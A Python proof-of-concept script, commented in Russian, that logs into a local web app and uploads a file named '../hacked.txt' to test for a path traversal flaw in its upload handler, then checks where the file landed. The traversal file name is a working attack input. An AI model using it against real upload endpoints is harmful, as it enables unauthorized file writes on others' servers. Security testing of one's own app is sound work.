import requests
import os

print("=" * 50)
print("Path Traversal Attack Demo")
print("=" * 50)

# Устанавливаем сессию
session = requests.Session()

# Логинимся
print("[1] Логин как user1...")
login_data = {
    'username': 'user1',
    'password': 'pass'
}
response = session.post('http://localhost:5000/login', data=login_data)

if 'files' in response.text:
    print("[+] Успешно залогинились")
else:
    print("[-] Ошибка логина")
    exit()

# Создаём временный файл
print("[2] Создаём временный файл...")
with open('temp_for_upload.txt', 'w') as f:
    f.write('This file was uploaded using Path Traversal attack!')

# Загружаем файл с опасным именем
print("[3] Загружаем файл с именем ../hacked.txt...")
with open('temp_for_upload.txt', 'rb') as f:
    files = {'file': ('../hacked.txt', f)}
    upload_response = session.post('http://localhost:5000/upload', files=files)
    print(f"[+] Статус загрузки: {upload_response.status_code}")

# Проверяем результат
print("[4] Проверяем результат...")
if os.path.exists('hacked.txt'):
    print("\n" + "!" * 50)
    print("УЯЗВИМОСТЬ ПОДТВЕРЖДЕНА!")
    print(f"Файл hacked.txt сохранился в: {os.path.abspath('hacked.txt')}")
    print("!" * 50)

    # Показываем содержимое
    with open('hacked.txt', 'r') as f:
        print(f"\nСодержимое файла: {f.read()}")
else:
    print("[-] Файл hacked.txt не найден в корне проекта")

    # Проверим, может он в папке storage?
    if os.path.exists('storage/1/hacked.txt'):
        print("[-] Файл сохранился в storage/1/ — уязвимости нет")
    elif os.path.exists('../hacked.txt'):
        print(f"[!] Файл сохранился на уровень выше: {os.path.abspath('../hacked.txt')}")

# Очистка
print("\n[5] Очистка...")
if os.path.exists('temp_for_upload.txt'):
    os.remove('temp_for_upload.txt')
    print("[+] Временные файлы удалены")

print("\nГотово!")